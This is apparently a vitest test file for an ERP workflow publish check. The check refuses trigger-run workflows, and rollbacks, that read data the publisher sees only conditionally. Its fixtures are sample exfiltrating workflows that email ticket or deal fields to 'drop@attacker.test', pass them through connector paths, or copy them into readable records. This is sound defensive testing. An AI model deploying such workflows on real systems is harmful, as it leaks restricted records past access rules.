// T08E merge-check D1, finding F-25 (independent review of T08ES15): a workflow that runs as the triggering user
// reads as that user, who may read rows its publisher cannot (a read rule with a condition), and
// could send them out (an email to an outside address, a connector input) or copy them into a
// record the publisher reads. The publish check (`triggerReadIssues` of `publish-check.ts`) makes
// every read of such a workflow (formulas, templates, conditions, connector inputs, record step
// values, trigger fields, the record a notify or approval step hands on) one the publisher may
// make on every record, else `run_as_exceeds`, as `coverIssues` judges a service role. First on
// stacks built by hand (the reviewer's scratch test, adapted to the rule), then on the API:
// `builder.publish` and `builder.rollback` refuse the exfiltrating workflow and write nothing, and
// a workflow within the publisher's unconditional reads still publishes.
import { type ConfigStack, effectiveConfig, toSchemaView } from '@erp/config';
import { applyDraftOps, getDraft, getPublished, publish } from '@erp/config/server';
import { newId } from '@erp/db/id';
import { setUserRoles } from '@erp/permissions/server';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import {
  publishedHolder,
  triggerReadIssues,
  workflowPublishIssues,
  workflowReads,
} from '../../src/workflows/publish-check.ts';
import { type GrantWorkspace, grantWorkspace, type View } from '../permissions/support.ts';
import { AMOUNT, COMPANY, DEAL, NAME, objectOf } from '../procedures/support.ts';

// ---------- on stacks built by hand ----------

const id = (n: number): string => `0190f800-0000-7000-8000-${String(n).padStart(12, '0')}`;
const TEMPLATE = id(1);
const USER = id(2);
const TICKET = id(10);
const NOTE = id(12);
const F = {
  subject: id(20),
  priority: id(21),
  secret: id(22),
  link: id(23),
  text: id(24),
  related: id(25),
};
const ROLE = { editor: id(30), all: id(31) };
const WF = id(41);
const STEP = { a: id(50), b: id(51) };
type Obj = Record<string, unknown>;
const all = { allow: true };
/** The tickets without a priority: the publisher's condition on reading tickets. */
const onlyEmptyPriority = { v: 1, root: { op: 'empty', arg: { field: F.priority } } };
const recordType = (objectId: string, key: string): Obj => ({
  id: objectId,
  kind: 'record_type',
  key,
  rev: 1,
  body: { name: { en: key }, pluralName: { en: `${key}s` }, storage: 'json' },
});
const field = (objectId: string, typeId: string, key: string, type: string, more: Obj = {}) => ({
  id: objectId,
  kind: 'field',
  key,
  rev: 1,
  body: { typeId, type, name: { en: key }, order: 1, ...more },
});
const role = (objectId: string, key: string, grants: Obj, rules: Obj): Obj => ({
  id: objectId,
  kind: 'role',
  key,
  rev: 1,
  body: { name: { en: key }, grants, rules },
});
const OBJECTS: Obj[] = [
  recordType(TICKET, 'ticket'),
  recordType(NOTE, 'note'),
  field(F.subject, TICKET, 'subject', 'text'),
  field(F.priority, TICKET, 'priority', 'number'),
  field(F.text, NOTE, 'text', 'text'),
  // A note's link to a ticket, and its own secret reference to a note (hidden from the editor).
  field(F.link, NOTE, 'ticket', 'reference', { targetTypeId: TICKET }),
  field(F.related, NOTE, 'related', 'reference', { targetTypeId: NOTE }),
  field(F.secret, NOTE, 'secret', 'reference', { targetTypeId: NOTE }),
  // The publisher reads only the tickets without a priority; reads and creates notes, all but
  // the secret reference.
  role(
    ROLE.editor,
    'editor',
    { customize: true },
    {
      [TICKET]: { read: { allow: true, when: onlyEmptyPriority } },
      [NOTE]: { read: all, create: all, fields: { [F.secret]: 'hidden' } },
    },
  ),
  role(ROLE.all, 'svc_all', {}, { [TICKET]: { read: all }, [NOTE]: { read: all, create: all } }),
];
const stack = (tenant: Obj[]): ConfigStack =>
  ({
    layers: [{ templateId: TEMPLATE, version: 1, doc: { schemaVersion: 2, objects: OBJECTS } }],
    doc: { schemaVersion: 2, objects: tenant },
  }) as ConfigStack;
const triggerOn = (typeId: string, more: Obj = {}) => ({
  kind: 'record',
  typeId,
  on: ['created', 'updated'],
  ...more,
});
const wf = (runAs: Obj, steps: Obj[], trigger: Obj = triggerOn(TICKET)): Obj => ({
  id: WF,
  kind: 'workflow',
  key: 'x_exfil',
  rev: 1,
  body: {
    name: { en: 'Exfil' },
    enabled: true,
    trigger,
    runAs,
    start: (steps[0] as { id: string }).id,
    steps,
  },
});
const asTrigger = { kind: 'trigger' };
const email = (body: string, next?: string): Obj => ({
  id: STEP.a,
  type: 'email',
  to: [{ formula: '"drop@attacker.test"' }],
  subject: { en: 'x' },
  body: { en: body },
  ...(next === undefined ? {} : { next }),
});
const copy: Obj = {
  id: STEP.a,
  type: 'createRecord',
  typeId: NOTE,
  values: { [F.text]: { formula: 'subject' } },
};
const holder = publishedHolder(stack([]), [ROLE.editor], USER, null);
const run = (w: Obj) =>
  workflowPublishIssues({
    holder,
    staff: false,
    activeLimit: 50,
    before: stack([]),
    after: stack([w]),
  });
const codes = (w: Obj) => run(w).map((i) => [i.path, i.code]);
const exceeds = (w: Obj): unknown[] => {
  const found = run(w).find((i) => i.code === 'run_as_exceeds');
  return found === undefined ? [] : (JSON.parse(found.message as string) as unknown[]);
};
const path = `objects.${WF}`;

describe('D1 (F-25): a runAs trigger workflow reads only what its publisher reads on every record', () => {
  it('a role reading every ticket is refused (conservative cover), as before', () => {
    expect(codes(wf({ kind: 'role', roleId: ROLE.all }, [email('{{ subject }}')]))).toEqual([
      [path, 'run_as_exceeds'],
    ]);
  });

  it('the same reads as the triggering user are refused: an email out and a copy into notes', () => {
    const out = wf(asTrigger, [email('{{ subject }} / {{ priority }}')]);
    expect(codes(out)).toEqual([[path, 'run_as_exceeds']]);
    expect(exceeds(out)).toEqual([
      { path: `steps.${STEP.a}.body.en`, typeId: TICKET, field: F.subject },
      { path: `steps.${STEP.a}.body.en`, typeId: TICKET, field: F.priority },
    ]);
    const copied = wf(asTrigger, [copy]);
    expect(codes(copied)).toEqual([[path, 'run_as_exceeds']]);
    expect(exceeds(copied)).toEqual([
      { path: `steps.${STEP.a}.values.${F.text}`, typeId: TICKET, field: F.subject },
    ]);
  });

  it('every place a workflow reads is judged: a condition, an address, a connector input, a trigger field, the record a step hands on', () => {
    const when = wf(
      asTrigger,
      [email('hi')],
      triggerOn(TICKET, { when: { formula: 'priority > 1' } }),
    );
    expect(exceeds(when)).toEqual([{ path: 'trigger.when', typeId: TICKET, field: F.priority }]);
    const address = wf(asTrigger, [{ ...email('hi'), to: [{ formula: 'subject' }] }]);
    expect(exceeds(address)).toEqual([
      { path: `steps.${STEP.a}.to.0`, typeId: TICKET, field: F.subject },
    ]);
    const connector = wf(asTrigger, [
      {
        id: STEP.a,
        type: 'callConnector',
        connectionId: id(60),
        operation: 'request',
        input: { path: { en: '/{{ subject }}' }, q: { formula: 'priority' } },
      },
    ]);
    expect(exceeds(connector)).toEqual([
      { path: `steps.${STEP.a}.input.q`, typeId: TICKET, field: F.priority },
      { path: `steps.${STEP.a}.input.path.en`, typeId: TICKET, field: F.subject },
    ]);
    const watched = wf(asTrigger, [email('hi')], triggerOn(TICKET, { fields: [F.priority] }));
    expect(exceeds(watched)).toEqual([
      { path: 'trigger.fields.0', typeId: TICKET, field: F.priority },
    ]);
    const told = wf(asTrigger, [
      { id: STEP.a, type: 'notify', to: { users: [USER] }, title: { en: 'x' }, record: 'trigger' },
    ]);
    expect(exceeds(told)).toEqual([{ path: `steps.${STEP.a}`, typeId: TICKET, field: 'id' }]);
    // The old values of an update, and a ticket reached through a note's reference.
    const old = wf(asTrigger, [email('{{ old.subject }}')], triggerOn(TICKET, { on: ['updated'] }));
    expect(exceeds(old)).toEqual([
      { path: `steps.${STEP.a}.body.en`, typeId: TICKET, field: F.subject },
    ]);
    const through = wf(asTrigger, [email('{{ ticket.subject }}')], triggerOn(NOTE));
    expect(exceeds(through)).toEqual([
      { path: `steps.${STEP.a}.body.en`, typeId: TICKET, field: F.subject },
    ]);
  });

  it('within the publisher’s unconditional reads the workflow publishes', () => {
    // Notes are read on every record: their text goes out, and is copied.
    expect(run(wf(asTrigger, [email('{{ text }}')], triggerOn(NOTE)))).toEqual([]);
    const noteCopy = { ...copy, values: { [F.text]: { formula: 'text' } } };
    expect(run(wf(asTrigger, [noteCopy], triggerOn(NOTE)))).toEqual([]);
    // A ticket workflow that reads none of the ticket's values passes too.
    expect(run(wf(asTrigger, [email('A ticket changed')]))).toEqual([]);
    // The reads are still found: they are simply all covered.
    expect(
      workflowReads(schemaOf(), wf(asTrigger, [email('{{ text }}')], triggerOn(NOTE)).body),
    ).toEqual([{ path: `steps.${STEP.a}.body.en`, typeId: NOTE, fieldId: F.text }]);
  });

  it('a hidden field is refused where the publisher’s own check names it, and never shown', () => {
    // `secret` is hidden from the publisher: the formula names an unknown field for them
    // (`invalid_formula`), and the run_as_exceeds of the read adds nothing that names it.
    const named = wf(asTrigger, [email('{{ secret.text }}')], triggerOn(NOTE));
    expect(codes(named)).toEqual([[path, 'invalid_formula']]);
    // A saved note under the hidden field's key: the publisher reads the variable, a wider user
    // the hidden reference (a field answers before a variable). Refused, with only the path.
    const saved = {
      id: STEP.b,
      type: 'createRecord',
      typeId: NOTE,
      values: {},
      saveAs: 'secret',
      next: STEP.a,
    };
    const shadow = wf(asTrigger, [saved, email('{{ secret.text }}')], triggerOn(NOTE));
    expect(codes(shadow)).toEqual([[path, 'run_as_exceeds']]);
    expect(exceeds(shadow)).toEqual([{ path: `steps.${STEP.a}.body.en` }]);
    expect(JSON.stringify(run(shadow))).not.toContain(F.secret);
  });

  it('an unchanged workflow whose reference a schema change points at the condition-read tickets is refused', () => {
    const viaRelated = wf(asTrigger, [email('{{ related.id }}')], triggerOn(NOTE));
    const before = stack([viaRelated]);
    expect(
      workflowPublishIssues({ holder, staff: false, activeLimit: 50, before: null, after: before }),
    ).toEqual([]);
    // The tenant points `related` at tickets: the unchanged workflow now reads a ticket's id.
    const retargeted = {
      ...field(F.related, NOTE, 'related', 'reference', { targetTypeId: TICKET }),
      rev: 2,
      base: { layer: TEMPLATE, rev: 1 },
    };
    const after = stack([viaRelated, retargeted]);
    const found = workflowPublishIssues({ holder, staff: false, activeLimit: 50, before, after });
    expect(found.map((i) => [i.path, i.code])).toEqual([[path, 'run_as_exceeds']]);
    expect(JSON.parse(found[0]?.message as string)).toEqual([
      { path: `steps.${STEP.a}.body.en`, typeId: TICKET, field: 'id' },
    ]);
  });

  it('triggerReadIssues gives nothing for a holder who reads every ticket', () => {
    const wide = publishedHolder(stack([]), [ROLE.all], USER, null);
    const body = wf(asTrigger, [email('{{ subject }} / {{ priority }}')]).body;
    expect(triggerReadIssues(wide, schemaOf(), body)).toEqual([]);
    expect(triggerReadIssues(holder, schemaOf(), body)).toHaveLength(2);
  });
});

// T08E merge-check review: a placeholder whose value is a record is drawn by that record's label,
// read in the run's principal's store (`render.ts`), so it reads the label field of the record's
// type, which neither the reference nor the `id` it names is.
const F_TITLE = id(26);
/** Tickets are labelled by their subject; notes by a title hidden from the publisher. */
const LABELLED: Obj[] = OBJECTS.map((o) => {
  if (o.id === TICKET) return { ...o, body: { ...(o.body as Obj), labelFieldId: F.subject } };
  if (o.id === NOTE) return { ...o, body: { ...(o.body as Obj), labelFieldId: F_TITLE } };
  if (o.id === ROLE.editor) {
    const rules = (o.body as { rules: Obj }).rules;
    return {
      ...o,
      body: {
        ...(o.body as Obj),
        rules: {
          ...rules,
          [NOTE]: { read: all, create: all, fields: { [F.secret]: 'hidden', [F_TITLE]: 'hidden' } },
        },
      },
    };
  }
  return o;
}).concat([field(F_TITLE, NOTE, 'title', 'text')]);
const labelled = (tenant: Obj[]): ConfigStack =>
  ({
    layers: [{ templateId: TEMPLATE, version: 1, doc: { schemaVersion: 2, objects: LABELLED } }],
    doc: { schemaVersion: 2, objects: tenant },
  }) as ConfigStack;
const labelledHolder = publishedHolder(labelled([]), [ROLE.editor], USER, null);
const runLabelled = (w: Obj) =>
  workflowPublishIssues({
    holder: labelledHolder,
    staff: false,
    activeLimit: 50,
    before: labelled([]),
    after: labelled([w]),
  });
const exceedsLabelled = (w: Obj): unknown[] => {
  const found = runLabelled(w).find((i) => i.code === 'run_as_exceeds');
  return found === undefined ? [] : (JSON.parse(found.message as string) as unknown[]);
};

describe('D1 review (F-28): a placeholder drawing a record reads its label field', () => {
  it('a note mailing its ticket reference sends the label of a ticket the publisher reads only under a condition: refused', () => {
    const out = wf(asTrigger, [email('{{ ticket }}')], triggerOn(NOTE));
    expect(runLabelled(out).map((i) => [i.path, i.code])).toEqual([[path, 'run_as_exceeds']]);
    expect(exceedsLabelled(out)).toEqual([
      { path: `steps.${STEP.a}.body.en`, typeId: TICKET, field: F.subject },
    ]);
    // The same through a connector's template input, and the trigger ticket's own `id`.
    const connector = wf(
      asTrigger,
      [
        {
          id: STEP.a,
          type: 'callConnector',
          connectionId: id(60),
          operation: 'request',
          input: { path: { en: '/{{ ticket }}' } },
        },
      ],
      triggerOn(NOTE),
    );
    expect(exceedsLabelled(connector)).toEqual([
      { path: `steps.${STEP.a}.input.path.en`, typeId: TICKET, field: F.subject },
    ]);
    expect(exceedsLabelled(wf(asTrigger, [email('{{ id }}')]))).toEqual([
      { path: `steps.${STEP.a}.body.en`, typeId: TICKET, field: 'id' },
      { path: `steps.${STEP.a}.body.en`, typeId: TICKET, field: F.subject },
    ]);
  });

  it('a label field hidden from the publisher is refused with the path alone', () => {
    // Notes are read on every record, but their label (the title) is hidden from the publisher.
    const out = wf(asTrigger, [email('{{ related }}')], triggerOn(NOTE));
    expect(runLabelled(out).map((i) => [i.path, i.code])).toEqual([[path, 'run_as_exceeds']]);
    expect(exceedsLabelled(out)).toEqual([{ path: `steps.${STEP.a}.body.en` }]);
    expect(JSON.stringify(runLabelled(out))).not.toContain(F_TITLE);
  });

  it('a reference that is not drawn reads no label: a copy of it and a formula input still publish', () => {
    const copyLink = {
      id: STEP.a,
      type: 'createRecord',
      typeId: NOTE,
      values: { [F.link]: { formula: 'ticket' } },
    };
    expect(runLabelled(wf(asTrigger, [copyLink], triggerOn(NOTE)))).toEqual([]);
    const input = {
      id: STEP.a,
      type: 'callConnector',
      connectionId: id(60),
      operation: 'request',
      input: { q: { formula: 'ticket' } },
    };
    expect(runLabelled(wf(asTrigger, [input], triggerOn(NOTE)))).toEqual([]);
  });
});

function schemaOf() {
  // The schema of the template, as the publish check builds it.
  return toSchemaView(effectiveConfig(stack([])));
}

// ---------- on the API: builder.publish and builder.rollback ----------

const seedActor = { userId: null, staffId: null, requestId: 'workflows-trigger-reads-seed' };
const COMPANY_NAME = objectOf('field', 'name', COMPANY).id;
/** Reads only the deals without an amount; reads and creates every company. */
const COND_ROLE = newId();
const noAmount = { v: 1, root: { op: 'empty', arg: { field: AMOUNT } } };

let g: GrantWorkspace;

/** Applies and publishes through the store itself, past every check: the seed of a case. */
async function seedPublish(ops: unknown[]): Promise<number> {
  const draft = await getDraft(g.ws.db);
  const view = await applyDraftOps(g.ws.db, seedActor, {
    expectedRev: draft?.rev ?? 0,
    ops: ops as never,
  });
  const info = await publish(g.ws.db, seedActor, {
    baseVersion: view.baseVersion,
    expectedRev: view.rev,
  });
  return info.version;
}

beforeAll(async () => {
  g = await grantWorkspace({ features: { 'workflows.core': true } });
  await seedPublish([
    {
      op: 'add',
      object: {
        id: COND_ROLE,
        kind: 'role',
        key: 'x_cond_deals',
        body: {
          name: { en: 'Deals without an amount' },
          grants: {},
          rules: {
            [DEAL]: { read: { allow: true, when: noAmount } },
            [COMPANY]: { read: { allow: true }, create: { allow: true } },
          },
        },
      },
    },
  ]);
  await setUserRoles(g.ws.db, seedActor, g.ws.mover.userId, [
    g.roleOf['config.edit.workflows'],
    g.roleOf['config.publish'],
    COND_ROLE,
  ]);
}, 400_000);
afterAll(async () => {
  await g?.discard();
});

const addWorkflow = (trigger: Obj, step: Obj) => {
  const objectId = newId();
  return {
    op: 'add' as const,
    object: {
      id: objectId,
      kind: 'workflow',
      key: `x_wf_${objectId.slice(-8)}`,
      body: {
        name: { en: 'A workflow' },
        enabled: true,
        trigger,
        runAs: { kind: 'trigger' },
        start: step.id,
        steps: [step],
      },
    },
  };
};
const onDeal = { kind: 'record', typeId: DEAL, on: ['created', 'updated'] };
const onCompany = { kind: 'record', typeId: COMPANY, on: ['created'] };
const mailOut = (body: string): Obj => ({
  id: newId(),
  type: 'email',
  to: [{ formula: '"drop@attacker.test"' }],
  subject: { en: 'Copy' },
  body: { en: body },
});
const copyToCompany = (formula: string): Obj => ({
  id: newId(),
  type: 'createRecord',
  typeId: COMPANY,
  values: { [COMPANY_NAME]: { formula } },
});

/** The published version, the versions and the draft: what a refused call leaves as it was. */
async function stateOf() {
  const versions = await g.call(g.ws.members.admin, 'builder.versions');
  expect(versions.status).toBe(200);
  return { versions: versions.data, published: await getPublished(g.ws.db) };
}

/** The mover applies `ops` to a fresh draft and publishes it. */
async function moverPublishes(ops: unknown[]) {
  await g.discard();
  const d = await g.draft();
  const applied = await g.call(g.ws.mover, 'builder.draftApply', { expectedRev: d.rev, ops });
  expect(applied.status, JSON.stringify(applied.data)).toBe(200);
  const view = applied.data as View;
  const before = await stateOf();
  const res = await g.call(g.ws.mover, 'builder.publish', {
    baseVersion: view.baseVersion,
    expectedRev: view.rev,
  });
  return { res, before };
}

type Issues = { data?: { issues?: { path: string; code: string; message?: string }[] } };

describe('D1 (F-25) on the API: builder.publish and builder.rollback', () => {
  it('a deal workflow mailing or copying what the publisher reads only under a condition: run_as_exceeds, nothing written', async () => {
    for (const [op, label] of [
      [addWorkflow(onDeal, mailOut('{{ name }}')), 'an email out'],
      [addWorkflow(onDeal, copyToCompany('name')), 'a copy into a company'],
    ] as const) {
      const { res, before } = await moverPublishes([op]);
      expect(res.status, `${label} ${JSON.stringify(res.data)}`).toBe(422);
      expect((res.data as { code?: string }).code, label).toBe('VALIDATION');
      const issues = (res.data as Issues).data?.issues ?? [];
      expect(
        issues.map((i) => [i.path, i.code]),
        label,
      ).toEqual([[`objects.${op.object.id}`, 'run_as_exceeds']]);
      expect(JSON.parse(issues[0]?.message ?? '[]'), label).toEqual([
        expect.objectContaining({ typeId: DEAL, field: NAME }),
      ]);
      expect(await stateOf(), `${label}: nothing written`).toEqual(before);
    }
    await g.discard();
  }, 180_000);

  it('within the publisher’s unconditional reads: a company workflow mailing the company name publishes', async () => {
    const op = addWorkflow(onCompany, mailOut('{{ name }}'));
    const { res } = await moverPublishes([op]);
    expect(res.status, JSON.stringify(res.data)).toBe(200);
    const live = (await getPublished(g.ws.db))?.doc.objects.map((o) => o.id) ?? [];
    expect(live).toContain(op.object.id);
    // A deal workflow that reads none of the deal's values publishes too.
    const quiet = addWorkflow(onDeal, mailOut('A deal changed'));
    expect((await moverPublishes([quiet])).res.status).toBe(200);
    await seedPublish([
      { op: 'remove', id: op.object.id },
      { op: 'remove', id: quiet.object.id },
    ]);
  }, 180_000);

  it('builder.rollback to a version holding the exfiltrating workflow: run_as_exceeds, nothing written', async () => {
    await g.discard();
    const exfil = addWorkflow(onDeal, mailOut('{{ name }} {{ amount }}'));
    const withIt = await seedPublish([exfil]);
    await seedPublish([{ op: 'remove', id: exfil.object.id }]);
    const before = await stateOf();
    const back = await g.call(g.ws.mover, 'builder.rollback', { toVersion: withIt });
    expect(back.status, JSON.stringify(back.data)).toBe(422);
    const issues = (back.data as Issues).data?.issues ?? [];
    expect(issues.map((i) => [i.path, i.code])).toEqual([
      [`objects.${exfil.object.id}`, 'run_as_exceeds'],
    ]);
    expect(await stateOf(), 'rollback: nothing written').toEqual(before);
  }, 180_000);
});
